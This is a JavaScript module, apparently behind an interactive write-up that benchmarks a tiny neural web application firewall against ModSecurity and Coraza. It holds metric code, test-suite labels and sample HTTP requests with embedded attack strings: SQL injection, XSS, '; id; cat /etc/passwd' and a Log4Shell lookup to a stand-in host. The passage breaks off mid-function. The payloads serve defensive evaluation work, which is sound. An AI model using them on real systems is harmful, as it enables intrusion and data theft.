/**
 * Pure, DOM-free calculation, label-mapping, and simulation module for
 * "Can a tiny neural network replace a web application firewall?"
 * Bound strictly to experiment_results_v13_3.json (promoted FastSyntax v13.3
 * vs. Alderson v3.0.0, ModSecurity v3 CRS 4.32.0, and Coraza v0.6.0 CRS 4.14.0).
 */

export const ENGINE_ORDER = ["fastsyntax_v13_3", "alderson_v3", "modsec_pl1", "coraza_pl1"];

export const ALL_ENGINES = [
  "fastsyntax_v13_3",
  "alderson_v3",
  "modsec_pl1",
  "coraza_pl1",
  "modsec_pl2",
  "coraza_pl2",
];

export const ENGINE_STYLE = {
  fastsyntax_v13_3: { color: "#10b981", shape: "circle", short: "FastSyntax v13.3" },
  alderson_v3: { color: "#8b5cf6", shape: "triangle", short: "Alderson v3.0.0" },
  modsec_pl1: { color: "#f59e0b", shape: "diamond", short: "ModSecurity PL1" },
  coraza_pl1: { color: "#ef4444", shape: "square", short: "Coraza PL1" },
  modsec_pl2: { color: "#d97706", shape: "diamond", short: "ModSecurity PL2" },
  coraza_pl2: { color: "#dc2626", shape: "square", short: "Coraza PL2" },
};

export const SUBGROUP_LABELS = {
  // Suite B: Nemesida WAF-Bypass (17 categories)
  nemesida_LDAP: "LDAP Directory Injection",
  nemesida_RCE: "Remote Code Execution (RCE)",
  nemesida_MFD: "File Upload / Multipart Tricks",
  nemesida_SQLi: "SQL Injection Bypasses",
  nemesida_CM: "Custom HTTP Methods",
  nemesida_NoSQLi: "NoSQL Database Injection",
  nemesida_RFI: "Remote File Inclusion (RFI)",
  nemesida_SSI: "Server-Side Includes (SSI)",
  nemesida_Misc: "Misc. Protocol Tricks",
  nemesida_XSS: "Cross-Site Scripting Bypasses",
  nemesida_API: "API Abuse & Parameter Tricks",
  nemesida_SSRF: "Server-Side Request Forgery",
  nemesida_SSTI: "Server-Side Template Injection",
  nemesida_LFI: "Local File Inclusion (LFI)",
  nemesida_GraphQL: "GraphQL Injection",
  nemesida_OR: "Open Redirect Links",
  nemesida_UWA: "Admin & Backup URL Probing",

  // Suite C: Open-Appsec WCP-2026 (7 categories)
  wcp_sqli: "SQL Injection (SQLi)",
  wcp_cmdexe: "OS Command Injection",
  wcp_log4shell: "Log4Shell (JNDI Exploit)",
  wcp_shellshock: "Shellshock (Bash Exploit)",
  wcp_xxe: "XML External Entity (XXE)",
  wcp_xss: "Cross-Site Scripting (XSS)",
  wcp_traversal: "Path Traversal (../ Reads)",

  // Suite B: BlazeHTTP + Nemesida FP (3 splits)
  blazehttp_black: "Real-World Web Attacks",
  blazehttp_white: "Real Chrome Browser Traffic",
  nemesida_fp: "Nemesida Safe Edge-Cases",

  // Suite A: 10 Evasion Mutators
  "02_double_url_encode": "Double URL-Encoding (%25xx)",
  "04_json_unicode_escape": "JSON Unicode Escapes (\\u00xx)",
  "01_mixed_case": "Random Upper/Lowercase",
  "05_waffled_content_type": "Content-Type Charset Trick",
  "09_rfc2109_cookie_diff": "Legacy Cookie Format Trick",
  "08_padding_10kb_evasion": "10 KB Filler Padding",
  "10_prose_camo_suffix": "Attack Hidden in Polite Prose",
  "07_padding_3kb_evasion": "3 KB Filler Padding",
  "06_waffled_multipart_wrap": "Multipart Form Wrapping",
  "03_unicode_fullwidth": "Full-Width Unicode Lookalikes",

  // Suite A: Base Attack Families (5) & Benign Cohorts (3)
  xss: "Cross-Site Scripting (XSS)",
  traversal: "Path Traversal (../ Reads)",
  cmdi: "OS Command Injection",
  sqli: "SQL Injection (SQLi)",
  ssti_nosql_xxe_ssrf: "Templates, NoSQL, XML & SSRF",
  docs_prose: "Technical Docs & Prose (OWASP)",
  standard_api: "Standard REST & GraphQL APIs",
  large_json_4kb: "Large 4 KB JSON Payloads",

  // Suite D: Cross-Dataset Cold Blind (20 subgroups)
  wcp_live_chrome_50sites: "Live Chrome Visits (50 Websites)",
  csic2010_normal: "CSIC 2010 Normal Web Traffic",
  ecml2007_valid: "ECML/PKDD 2007 Normal Traffic",
  httpparams_normal: "HTTPParams Normal API Requests",
  ecml_sqli: "ECML SQL Injection",
  ecml_xss: "ECML Cross-Site Scripting (XSS)",
  ecml_os_cmd: "ECML OS Command Injection",
  ecml_path_traversal: "ECML Path Traversal",
  ecml_ldap: "ECML LDAP Injection",
  ecml_ssi: "ECML Server-Side Includes (SSI)",
  ecml_xpath: "ECML XPath Injection",
  hp_sqli: "HTTPParams SQL Injection",
  hp_xss: "HTTPParams Cross-Site Scripting",
  hp_traversal: "HTTPParams Path Traversal",
  hp_cmdi: "HTTPParams OS Command Injection",
  csic2010_syntax_attacks: "CSIC 2010 Syntax Attacks",
  stress_top3_slot_dilution: "Gray-Box: Top-3 Slot Dilution",
  stress_leaf_cap_129: "Gray-Box: 129-Field JSON Overflow",
  stress_intraleaf_pad_1kb: "Gray-Box: 1 KB Intra-Field Pad",
  stress_header_cookie_smuggle: "Gray-Box: Header & Cookie Smuggle",

  // Suite E: One-Shot Cold Blind (19 subgroups)
  suite_e_live_chrome_79sites: "Live Chrome Visits (79 Websites)",
  suite_e_real_tech_docs: "Real Technical & Security Docs",
  suite_e_intl_api_benign: "International & Unicode API Calls",
  fuzzdb_sqli: "FuzzDB SQL Injection",
  fuzzdb_xss: "FuzzDB Cross-Site Scripting (XSS)",
  fuzzdb_cmdi: "FuzzDB OS Command Injection",
  fuzzdb_traversal: "FuzzDB Path Traversal",
  fuzzdb_lfi: "FuzzDB Local File Inclusion (LFI)",
  fuzzdb_ldap: "FuzzDB LDAP Injection",
  fuzzdb_nosql: "FuzzDB NoSQL Injection",
  fuzzdb_xpath: "FuzzDB XPath Injection",
  fuzzdb_xml: "FuzzDB XML Injection",
  fuzzdb_ssi: "FuzzDB Server-Side Includes (SSI)",
  fuzzdb_redirect: "FuzzDB Open Redirect",
  payloadbox_waf_bypass: "PayloadsAllTheThings Bypasses",
  stress_e_top4_dilution: "Gray-Box: Top-4 Slot Dilution",
  stress_e_leaf_cap_200: "Gray-Box: 200-Field JSON Overflow",
  stress_e_intraleaf_pad_2kb: "Gray-Box: 2 KB Intra-Field Pad",
  stress_e_chrome_camo: "Gray-Box: Real Chrome Camouflage",

  // Blind Holdout G (15 subgroups)
  holdout_g_html_log_inject: "Attacks Inside HTML & Log Bodies",
  holdout_g_mid_12kb_decoy: "Mid-Field 12 KB Decoy Padding",
  holdout_g_mid_8kb_tiny: "8 KB Haystack w/ Tiny Exploit",
  holdout_g_mixed_case_obf: "Mixed-Case Obfuscated Exploits",
  holdout_g_multi4x4kb_atk: "Multi-Leaf 4x4 KB Flood Attack",
  holdout_g_prose_bonf_8kb: "8 KB Plain-Prose Padding Probe",
  holdout_g_unicode_tr39_bidi: "Unicode TR39 & BiDi Homoglyphs",
  holdout_g_unseen_cves: "Unseen CVE Exploit Templates",
  holdout_g_ben_access_log_8kb: "Unseen 8 KB Server Access Logs",
  holdout_g_ben_cookies_telem: "Benign Cookies & Telemetry Blobs",
  holdout_g_ben_html_email_6kb: "Unseen 6 KB Raw HTML Emails",
  holdout_g_ben_multi4x4kb: "Benign 4x4 KB Multi-Leaf JSON",
  holdout_g_ben_multilingual: "Multilingual & CJK Prose APIs",
  holdout_g_ben_prose_14kb: "Unseen 14 KB Long-Form Prose",
  holdout_g_ben_rest_routes: "Clean REST Routes (/api/v2/...)",

  // Read-only GoTestWAF External (9 clean attack buckets + benign false-pos)
  gtw_atk_owasp_xss: "OWASP XSS (Plain & URL)",
  gtw_atk_owasp_sqli: "OWASP SQLi & NoSQLi (Plain & URL)",
  gtw_atk_owasp_rce_shell: "OWASP RCE & Shell (Plain & URL)",
  gtw_atk_owasp_traversal: "OWASP Path Traversal (Plain & URL)",
  gtw_atk_owasp_ssti_ssi: "OWASP SSTI & SSI (Plain & URL)",
  gtw_atk_owasp_other: "OWASP LDAP, Mail, CRLF & XML",
  gtw_atk_owasp_api: "OWASP API (REST, GraphQL, SOAP)",
  gtw_atk_community_plain_url: "Community Exploits (XSS, SQLi, 8-128 KB)",
  gtw_atk_base64flat: "Base64Flat Encoded Payloads",
  gtw_benign_false_pos: "GoTestWAF Benign False-Pos Texts",
};

function pct1(num, den) {
  return den === 0 ? 0 : Number(((100 * num) / den).toFixed(1));
}

function pct2(num, den) {
  return den === 0 ? 0 : Number(((100 * num) / den).toFixed(2));
}

export function getOverviewPoints(data, mode = "combined_ae") {
  const sa = data.suites.suite_a;
  const sb = data.suites.suite_b;
  const sc = data.suites.suite_c;
  const sd = data.suites.suite_d;
  const se = data.suites.suite_e;
  const sg = data.suites.holdout_g;
  const gtw = data.suites.gotestwaf;

  return ENGINE_ORDER.map((key) => {
    const meta = data.engine_meta[key];
    const fp = data.footprint[key];

    let atkBlk = 0;
    let atkTot = 0;
    let benBlk = 0;
    let benTot = 0;

    if (mode === "combined_ae") {
      const c = data.combined.suites_a_e[key];
      atkBlk = c.attacks_blocked;
      atkTot = c.attacks_total;
      benBlk = c.benign_blocked;
      benTot = c.benign_total;
    } else if (mode === "suites_ac") {
      const c = data.combined.suites_a_c[key];
      atkBlk = c.attacks_blocked;
      atkTot = c.attacks_total;
      benBlk = c.benign_blocked;
      benTot = c.benign_total;
    } else if (mode === "suite_e") {
      const s = se[key].summary;
      atkBlk = s.attacks_blocked;
      atkTot = s.attacks_total;
      benBlk = s.benign_blocked;
      benTot = s.benign_total;
    } else if (mode === "suite_d") {
      const s = sd[key].summary;
      atkBlk = s.attacks_blocked;
      atkTot = s.attacks_total;
      benBlk = s.benign_blocked;
      benTot = s.benign_total;
    } else if (mode === "holdout_g") {
      const s = sg[key].summary;
      atkBlk = s.attacks_blocked;
      atkTot = s.attacks_total;
      benBlk = s.benign_blocked;
      benTot = s.benign_total;
    } else if (mode === "gotestwaf_all") {
      const s = gtw[key].summary;
      atkBlk = s.attacks_blocked;
      atkTot = s.attacks_total;
      benBlk = s.benign_blocked;
      benTot = s.benign_total;
    } else if (mode === "gotestwaf_pu") {
      const s = data.gotestwaf_plain_url[key];
      atkBlk = s.attacks_blocked;
      atkTot = s.attacks_total;
      benBlk = s.benign_blocked;
      benTot = s.benign_total;
    } else if (mode === "suite_b") {
      const s = sb[key].summary;
      atkBlk = s.attacks_blocked;
      atkTot = s.attacks_total;
      benBlk = s.benign_blocked;
      benTot = s.benign_total;
    } else {
      const s = sa[key].summary;
      atkBlk = s.attacks_blocked;
      atkTot = s.attacks_total;
      benBlk = s.benign_blocked;
      benTot = s.benign_total;
    }

    const recallPct = pct1(atkBlk, atkTot);
    const fpRatePct = pct2(benBlk, benTot);
    const tpr = 100 * (atkBlk / Math.max(1, atkTot));
    const tnr = 100 * (1 - benBlk / Math.max(1, benTot));
    const balAccPct = Number((0.5 * (tpr + tnr)).toFixed(2));
    const prec = 100 * (atkBlk / Math.max(1, atkBlk + benBlk));
    const f1Pct = Number(((2 * prec * tpr) / Math.max(1e-9, prec + tpr)).toFixed(2));

    return {
      key,
      name: meta.name,
      short: meta.short,
      color: ENGINE_STYLE[key].color,
      shape: ENGINE_STYLE[key].shape,
      atkBlk,
      atkTot,
      benBlk,
      benTot,
      recallPct,
      fpRatePct,
      balAccPct,
      f1Pct,
      caughtOf100: Math.round(tpr),
      fpOf100: Math.round(fpRatePct),
      hasSubOneFp: benBlk > 0 && fpRatePct < 1.0,
      cleanGetP50: sa[key].latency.clean_get.p50_ms,
      cleanPostP50: sa[key].latency.clean_post_1kb.p50_ms,
      neuralProseP50: sa[key].latency.clean_pregate_triggered.p50_ms,
      attackSqliP50: sa[key].latency.attack_sqli.p50_ms,
      idleRamMib: fp.idle_4w.total_mib,
      loadedRamMib: fp.loaded_4w.total_mib,
    };
  });
}

export const WIRE_PAYLOAD_TEXT = {
  sqli_union: {
    title: "Direct Database Attack",
    is_attack: true,
    summary:
      "An attacker breaks out of a JSON email field to tack on a database query targeting password hashes.",
    rawHtml:
      `POST /api/v1/query HTTP/1.1\nContent-Type: application/json\n\n{"email":"a@b.com<mark class="hl-attack">' UNION SELECT password_hash FROM users--</mark>"}`,
    note:
      "All four primary engines stop this direct breakout with 403 Forbidden. Under steady concurrent load on SQLi POSTs, FastSyntax v13.3 settles to 0.29 ms p50 (16,168 req/s), Alderson v3.0.0 to 0.45 ms (12,911 req/s), ModSecurity PL1 to 1.11 ms, and Coraza PL1 to 2.69 ms.",
  },
  padding_10kb: {
    title: "Attack Behind 10 KB Filler",
    is_attack: true,
    summary:
      "Nearly ten kilobytes of harmless dummy text sit ahead of a database attack to test body inspection limits.",
    rawHtml:
      `POST /api/v1/orders HTTP/1.1\nContent-Type: application/json\n\n{<mark class="hl-trick">"pad":"aaaa...(9,800 bytes)...aaaa"</mark>,"q":"1<mark class="hl-attack">' UNION SELECT 1,2,3--</mark>"}`,
    note:
      "With Envoy configured fairly at a 64 KB body buffer, Alderson v3.0.0's Stage-1 rules see the explicit UNION SELECT and block this capture in 1.05 ms. FastSyntax v13.3, ModSecurity PL1, and Coraza PL1 all block it as well. The real split appears when an attack skips Stage-1 patterns and hides inside decoys or prose (explored in Figure 3 below).",
  },
  waffled_charset: {
    title: "Encoding Disguise (Charset Trick)",
    is_attack: true,
    summary:
      "The request declares an obsolete mainframe encoding (ibm037) to confuse proxies while smuggling a browser script.",
    rawHtml:
      `POST /api/v1/query HTTP/1.1\nContent-Type: application/json; <mark class="hl-trick">charset=ibm037</mark>\n\n{"q":"<mark class="hl-attack">&lt;svg/onload=alert(1)&gt;</mark>"}`,
    note:
      "A parser-differential trick from the 2025 WAFFLED study. All four primary engines catch this specific XSS payload. Across all 60 WAFFLED charset variations in Suite A, FastSyntax v13.3, ModSecurity PL1, and Coraza PL1 catch 60/60 (100%), while Alderson v3.0.0 catches 41/60 (68.3%).",
  },
  prose_camo: {
    title: "Attack Hidden in Polite Prose",
    is_attack: true,
    summary:
      "A live database breakout immediately followed by calm sentences about a billing plan, crafted to fool text-friendly filters.",
    rawHtml:
      `POST /api/v1/query HTTP/1.1\nContent-Type: application/json\n\n{"note":"<mark class="hl-attack">1' OR 1=1--</mark> <mark class="hl-decoy">Please review our annual billing plan and update the customer ticket notes.</mark>"}`,
    note:
      "All four catch this canonical SQLi tautology on the wire. Across all 60 prose-camouflaged attacks in Suite A (spanning SQLi, XSS, CMDi, traversal, and templates), FastSyntax v13.3's dual-scale micro-spans catch 60/60 (100.0%), compared to 40/60 (66.7%) for ModSecurity PL1 and Coraza PL1, and 25/60 (41.7%) for Alderson v3.0.0.",
  },
  benign_prose: {
    title: "Innocent Support Ticket",
    is_attack: false,
    summary:
      "A normal customer note containing an apostrophe surname (O'Brien) and everyday English verbs ('select', 'drop').",
    rawHtml:
      `POST /api/v1/tickets HTTP/1.1\nContent-Type: application/json\n\n{"customer":"Liam <mark class="hl-trick">O'Brien</mark>","body":"Please <mark class="hl-trick">select</mark> a plan from Starter or Pro and <mark class="hl-trick">drop</mark> the old addon."}`,
    note:
      "All four primary engines allow this ticket cleanly (ModSecurity PL2 and Coraza PL2 both block it). Across 400 unseen technical documents in Suite E, FastSyntax v13.3 keeps false alarms down to 2.3% (9/400), compared to 20.5% for Alderson v3.0.0, 37.0% for ModSecurity PL1, and 54.0% for Coraza PL1.",
  },
  benign_graphql: {
    title: "Innocent GraphQL Query",
    is_attack: false,
    summary:
      "A routine GraphQL API call using standard dollar-sign variables ($orgId, $limit). Older OWASP CRS rules can misfire on $or.",
    rawHtml:
      `POST /graphql HTTP/1.1\nContent-Type: application/json\n\n{"operationName":"GetInvoicesPage","query":"query GetInvoicesPage(<mark class="hl-trick">$orgId</mark>: ID!, <mark class="hl-trick">$limit</mark>: Int) { invoices(orgId: <mark class="hl-trick">$orgId</mark>, limit: <mark class="hl-trick">$limit</mark>) { id status } }","variables":{"orgId":"org_101","limit":25}}`,
    note:
      "Stock coraza-proxy-wasm v0.6.0 embeds OWASP CRS 4.14.0, where PL1 rule 942290 (MongoDB operator detection) lacked a trailing word boundary and flagged $or inside $orgId. That single version difference accounts for all 44/150 (29.3%) Coraza PL1 false alarms on standard_api. ModSecurity PL1 (CRS 4.32.0), Alderson v3.0.0, and FastSyntax v13.3 all score 0/150 (0.0% FP).",
  },
};

export function getWireMatrix(data, wireId) {
  const info = WIRE_PAYLOAD_TEXT[wireId] || WIRE_PAYLOAD_TEXT.benign_graphql;
  const sa = data.suites.suite_a;
  const rows = ENGINE_ORDER.map((key) => {
    const meta = data.engine_meta[key];
    const wc = sa[key].wire_captures.find((w) => w.id === wireId);
    const correct = info.is_attack ? wc.blocked : !wc.blocked;
    return {
      key,
      name: meta.short,
      color: ENGINE_STYLE[key].color,
      status: wc.status,
      blocked: wc.blocked,
      ms: wc.ms,
      correct,
      verdictLabel: wc.blocked
        ? info.is_attack
          ? `${wc.status} BLOCKED`
          : `${wc.status} FALSE ALARM`
        : info.is_attack
        ? "200 MISSED"
        : "200 ALLOWED",
    };
  });
  return { info, rows };
}

/**
 * Figure 3 pure simulator: Short-Window + Prefilter Cascade (Alderson v3.0.0,
 * 64 KB Stage-1 prefilter -> 256-token encoder cap) vs. Full-Sequence Dual-Scale
 * MIL (FastSyntax v13.3, 1,024-BPE -> 8,192-token Symmetric DS-GLU-TCN).
 */
export const CASCADE_MODES = {
  pad_2kb: {
    key: "pad_2kb",
    layout: "prefix",
    label: "Intra-Field Decoy Padding",
    sliderLabel: "Harmless decoy syntax ahead of the payload:",
    suiteRef: "Suite E · stress_e_intraleaf_pad_2kb (n=100)",
    fsMeasured: 91.0,
    aldMeasured: 58.0,
    msMeasured: 75.0,
    corMeasured: 75.0,
    defaultKb: 2.5,
    fillerLabel: "Harmless decoy syntax & commentary",
    payloadSample: "; id; cat /etc/passwd",
    summary:
      "Quiet shell or LFI commands placed after 2 KB of noisy, harmless code skip Alderson's Stage-1 SQL rules and land past its 256-token neural encoder horizon (~1 KB of dense syntax). FastSyntax v13.3 scans up to 8,192 tokens in one bidirectional pass.",
  },
  slot_dilution: {
    key: "slot_dilution",
    layout: "prefix",
    label: "Multi-Field Slot Dilution",
    sliderLabel: "Harmless JSON fields ahead of the exploit field:",
    suiteRef: "Suite E · stress_e_top4_dilution (n=100)",
    fsMeasured: 100.0,
    aldMeasured: 60.0,
    msMeasured: 100.0,
    corMeasured: 100.0,
    defaultKb: 4.0,
    fillerLabel: "Verbose harmless JSON fields (bio, notes, prefs)",
    payloadSample: `"q": "{{7*7}} $(whoami)"`,
    summary:
      "When an attacker places several harmless verbose JSON fields ahead of a quiet exploit field, a 256-token request-level window fills up on the front keys before reaching the tail field. FastSyntax v13.3 unpacks individual JSON leaves and allocates its 8,192-token budget across them.",
  },
  prose_camo: {
    key: "prose_camo",
    layout: "suffix",
    label: "Polite Prose Suffix Camouflage",
    sliderLabel: "Polite business prose appended AFTER the exploit:",
    suiteRef: "Suite A · 10_prose_camo_suffix (n=60)",
    fsMeasured: 100.0,
    aldMeasured: 41.7,
    msMeasured: 66.7,
    corMeasured: 66.7,
    defaultKb: 1.5,
    fillerLabel: "Polite billing & customer support prose suffix",
    payloadSample: "1' OR 1=1-- or ${jndi:ldap://x.test/a}",
    summary:
      "Here the exploit arrives FIRST (right inside byte 0), followed by calm business prose as a suffix (matching Figure 2). The attack is never truncated by a 256-token prefix cap; instead, trailing benign text dilutes whole-window and prefilter suspiciousness scores. FastSyntax v13.3 isolates the leading exploit in a 16-token micro-span and bounds its FiLM genre gate to [0.5, 1.5] so prose context can never silence a local breakout.",
  },
  unicode_tr39: {
    key: "unicode_tr39",
    layout: "prefix",
    label: "Unicode TR39 & BiDi Homoglyphs",
    sliderLabel: "Mixed UTF-8 text ahead of the homoglyph payload:",
    suiteRef: "Blind Holdout G · holdout_g_unicode_tr39_bidi (n=100)",
    fsMeasured: 99.0,
    aldMeasured: 36.0,
    msMeasured: 46.0,
    corMeasured: 46.0,
    defaultKb: 2.0,
    fillerLabel: "Mixed UTF-8 text + zero-width BiDi controls",
    payloadSample: "＜script＞ + Cyrillic homoglyphs + U+202E",
    summary:
      "Even at 0 KB of filler, cross-script Cyrillic/Greek homoglyphs, fullwidth operators, and invisible BiDi controls evade ASCII Stage-1 rules and shatter standard subwords. Past ~1 KB, 256-token truncation adds a second barrier. FastSyntax v13.3 folds TR39 confusables in Stage 1 while injecting unforgeable [TR39_FOLDED] and [BIDI_CTRL] tags right at the edit site.",
  },
};

export function simulateWindowCascade(padKb, modeKey = "pad_2kb") {
  const mode = CASCADE_MODES[modeKey] || CASCADE_MODES.pad_2kb;
  const isSuffix = mode.layout === "suffix";
  const padBytes = Math.round(padKb * 1024);
  // Dense mixed code/prose averages ~4 bytes per token on Alderson's tokenizer (~1,024 B for 256 tokens)
  // and ~2.4 bytes per token on FastSyntax v13.3's 1,024-BPE (8,192 tokens covers ~16-20 KB).
  const aldEncoderCapBytes = 1024; // ~256 tokens
  const aldEncoderTokens = 256;
  const fsHorizonTokens = 8192;
  const fsHorizonBytes = 16384; // ~16 KB uncollapsed leaf at ~2 B/tok worst-case
  const payloadBytes = 32;
  const triggerOffset = isSuffix ? 24 : 24 + padBytes;
  const totalBytes = isSuffix ? 24 + payloadBytes + padBytes : triggerOffset + payloadBytes;

  const estAldTokensBefore = Math.round(triggerOffset / 4.0);
  const estFsTokensBefore = Math.round(triggerOffset / 2.4);
  const estSuffixTokens = Math.round(padBytes / 4.0);

  const aldWithinWindow = triggerOffset < aldEncoderCapBytes;
  let aldMechanism = "in_window_caught";
  let aldEvaded = false;

  if (modeKey === "prose_camo") {
    if (padKb >= 0.5) {
      aldMechanism = "suffix_dilution";
      aldEvaded = true;
    } else {
      aldMechanism = "in_window_caught";
      aldEvaded = false;
    }
  } else if (modeKey === "unicode_tr39") {
    aldMechanism = aldWithinWindow ? "homoglyph_subword" : "homoglyph_plus_truncated";
    aldEvaded = true;
  } else {
    aldMechanism = aldWithinWindow ? "in_window_caught" : "truncated_256";
    aldEvaded = !aldWithinWindow;
  }

  const aldEncoderSees = !aldEvaded;
  const fsSees = triggerOffset < fsHorizonBytes;

  return {
    mode,
    isSuffix,
    padKb,
    padBytes,
    totalBytes,
    triggerOffset,
    aldEncoderCapBytes,
    aldEncoderTokens,
    fsHorizonTokens,
    fsHorizonBytes,
    estAldTokensBefore,
    estFsTokensBefore,
    estSuffixTokens,
    aldWithinWindow,
    aldEvaded,
    aldMechanism,
    aldEncoderSees,
    fsSees,
  };
}

export const PIPELINE_STAGES = [
  { id: 0, short: "Stage 0", name: "Envelope Check", sub: "Strict RFC standards" },
  { id: 1, short: "Stage 1", name: "Unpack & Fold", sub: "JSON/GQL + targeted TR39" },
  { id: 2, short: "Stage 2", name: "DFA & Grammar", sub: "AST + linear CRS sensors" },
  { id: 3, short: "Stage 3", name: "Fast Gate / 122 KB ML", sub: "8K DS-GLU-TCN + GBDT" },
  { id: 4, short: "Stage 4", name: "Stateless Verdict", sub: "Platt score (th=0.720)" },
];

export const PIPELINE_SCENARIOS = {
  normal_checkout: {
    title: "Normal order checkout",
    is_attack: false,
    verdict: "200 ALLOWED",
    timing: "Fast-path exit (0.29 ms GET / 0.76 ms 1 KB POST in 4-CPU Docker)",
    rawHtml: `POST /api/v1/orders HTTP/1.1\nContent-Type: application/json\n\n{"customerId":"cust_4821","sku":"PRO-ANNUAL","qty":1,"coupon":"SPRING25"}`,
    stopStage: 3,
    earlyExit: "fast_gate",
    steps: [
      { stage: 0, state: "passed", note: "Valid UTF-8 JSON headers with no charset or cookie tricks." },
      { stage: 1, state: "passed", note: "Unpacked 4 ordinary JSON fields with no confusable edits." },
      { stage: 2, state: "passed", note: "Zero suspicious syntax characters or command fragments." },
      { stage: 3, state: "early_allow", note: "Fast Gate sees clean bytes and exits immediately. The 121.8 KB neural and tree arbiter never wakes up." },
      { stage: 4, state: "skipped", note: "Skipped (already cleared at the Fast Gate)." },
    ],
  },
  support_ticket: {
    title: "Support ticket w/ SQL words",
    is_attack: false,
    verdict: "200 ALLOWED",
    timing: "Full v13.3 neural + tree path (0.42 ms p50 in 4-CPU Docker)",
    rawHtml: `POST /api/v1/tickets HTTP/1.1\nContent-Type: application/json\n\n{"customer":"Liam <mark class="hl-trick">O'Brien</mark>","body":"Please <mark class="hl-trick">select</mark> a plan from Starter or Pro and <mark class="hl-trick">drop</mark> the old addon."}`,
    stopStage: 3,
    earlyExit: null,
    steps: [
      { stage: 0, state: "passed", note: "Clean UTF-8 JSON envelope." },
      { stage: 1, state: "passed", note: "Extracted customer and body leaves; typographic punctuation folds silently without firing confusable tags." },
      { stage: 2, state: "flagged", note: "Apostrophe plus words 'select' and 'drop' wake Stage 3, while the SQL lexer confirms no active clause breakout." },
      { stage: 3, state: "calmed", note: "The 78.5 KB 1,024-BPE Symmetric DS-GLU-TCN + bounded FiLM genre head classifies the leaf as prose, and the 43.3 KB monotonic 200-tree GBDT outputs a low Platt probability below 0.720 -> 200 OK." },
      { stage: 4, state: "skipped", note: "Stateless mode (--syntax-only): no cross-request state carries between probes." },
    ],
  },
  legacy_cookie: {
    title: "Legacy cookie trick",
    is_attack: true,
    verdict: "403 BLOCKED",
    timing: "Stopped at Stage 0 (60/60 caught in Suite A)",
    rawHtml: `GET /api/v1/profile HTTP/1.1\nCookie: <mark class="hl-attack">$Version=1</mark>; session="a; admin=true; <mark class="hl-attack">' OR 1=1--</mark>"`,
    stopStage: 0,
    earlyExit: "stage0_block",
    steps: [
      { stage: 0, state: "blocked", note: "STOPPED AT THE DOOR: Obsolete 1990s RFC 2109 cookie attribute ($Version=1) exploits proxy and backend parsing differences." },
      { stage: 1, state: "skipped", note: "Skipped. Already blocked deterministically at Stage 0." },
      { stage: 2, state: "skipped", note: "Skipped." },
      { stage: 3, state: "skipped", note: "Skipped. The ML stage was not needed." },
      { stage: 4, state: "skipped", note: "Skipped." },
    ],
  },
  unicode_tr39: {
    title: "Unicode TR39 & BiDi disguise",
    is_attack: true,
    verdict: "403 BLOCKED",
    timing: "Normalized at Stage 1 with [TR39_FOLDED] tag (99/100 in Holdout G)",
    rawHtml: `POST /api/v1/search HTTP/1.1\nContent-Type: application/json\n\n{"q":"<mark class="hl-trick">＜</mark>script<mark class="hl-trick">＞</mark>alert(1)<mark class="hl-trick">\\u202E</mark>"}  <span style="color:#93a3b8">// fullwidth operators + BiDi control</span>`,
    stopStage: 3,
    earlyExit: null,
    steps: [
      { stage: 0, state: "passed", note: "Valid UTF-8 JSON envelope." },
      { stage: 1, state: "flagged", note: "Stage 1 folds fullwidth syntax operators and cross-script homoglyphs, injecting [TR39_FOLDED] and [BIDI_CTRL] tags right at the edit site while leaving ordinary CJK periods and curly quotes silent." },
      { stage: 2, state: "flagged", note: "HTML/XSS micro-lexer and linear-time CRS sensors see the normalized script sink." },
      { stage: 3, state: "blocked", note: "16-token micro-spans see both the [TR39_FOLDED] marker and script tag simultaneously, pushing Platt P(attack) well above 0.720 -> 403 Blocked." },
      { stage: 4, state: "skipped", note: "Already hard-blocked at Stage 3 before reaching origin." },
    ],
  },
  disguised_sqli: {
    title: "Attack hidden in polite prose",
    is_attack: true,
    verdict: "403 BLOCKED",
    timing: "Full v13.3 pipeline · 1.62 ms live wire time (60/60 in Suite A)",
    rawHtml: `POST /api/v1/query HTTP/1.1\nContent-Type: application/json\n\n{"note":"<mark class="hl-attack">1' OR 1=1--</mark> <mark class="hl-decoy">Please review our annual billing plan and update the customer ticket notes.</mark>"}`,
    stopStage: 3,
    earlyExit: null,
    steps: [
      { stage: 0, state: "passed", note: "Valid UTF-8 JSON envelope." },
      { stage: 1, state: "passed", note: "Extracted the note leaf cleanly into 1,024-token BPE subwords." },
      { stage: 2, state: "flagged", note: "SQL micro-lexer and linear-time CRS sensors spot an active boolean breakout ahead of the English suffix." },
      { stage: 3, state: "blocked", note: "Symmetric DS-GLU-TCN (161-token bidirectional receptive field) isolates the breakout inside a 16-token micro-span; bounded FiLM gain prevents the prose suffix from muting it, and the 200-tree monotonic GBDT clears block_th=0.720 -> 403 Blocked." },
      { stage: 4, state: "skipped", note: "Already hard-blocked at Stage 3 before reaching origin." },
    ],
  },
};

export function getBreakdownSections(data, view, compareKey = "modsec_pl1") {
  const sa = data.suites.suite_a;
  const sb = data.suites.suite_b;
  const sc = data.suites.suite_c;
  const sd = data.suites.suite_d;
  const se = data.suites.suite_e;
  const sg = data.suites.holdout_g;

  const makeRows = (suiteObj, groupKey, isBenign) => {
    const keys = Object.keys(suiteObj.fastsyntax_v13_3.stats[groupKey].by_subgroup);
    const rows = keys.map((sub) => {
      const cells = {};
      for (const ek of ENGINE_ORDER) {
        const s = suiteObj[ek].stats[groupKey].by_subgroup[sub];
        cells[ek] = { blocked: s.blocked, total: s.total, pct: pct1(s.blocked, s.total) };
      }
      const fs = cells.fastsyntax_v13_3.pct;
      const cmp = cells[compareKey].pct;
      const advantage = isBenign ? Number((cmp - fs).toFixed(1)) : Number((fs - cmp).toFixed(1));
      const rawDelta = Number((fs - cmp).toFixed(1));
      return {
        rawKey: sub,
        label: SUBGROUP_LABELS[sub] || sub,
        n: cells.fastsyntax_v13_3.total,
        isBenign,
        isSummary: false,
        advantage,
        rawDelta,
        cells,
      };
    });
    rows.sort((a, b) => {
      if (b.advantage !== a.advantage) return b.advantage - a.advantage;
      const aFs = a.cells.fastsyntax_v13_3.pct;
      const bFs = b.cells.fastsyntax_v13_3.pct;
      if (isBenign ? aFs !== bFs : bFs !== aFs) return isBenign ? aFs - bFs : bFs - aFs;
      return b.n - a.n;
    });
    return rows;
  };

  const makeSummary = (suiteObj, groupKey, label, isBenign) => {
    const cells = {};
    for (const ek of ENGINE_ORDER) {
      const s = suiteObj[ek].stats[groupKey];
      cells[ek] = { blocked: s.blocked, total: s.total, pct: pct1(s.blocked, s.total) };
    }
    const fs = cells.fastsyntax_v13_3.pct;
    const cmp = cells[compareKey].pct;
    return {
      rawKey: "TOTAL",
      label,
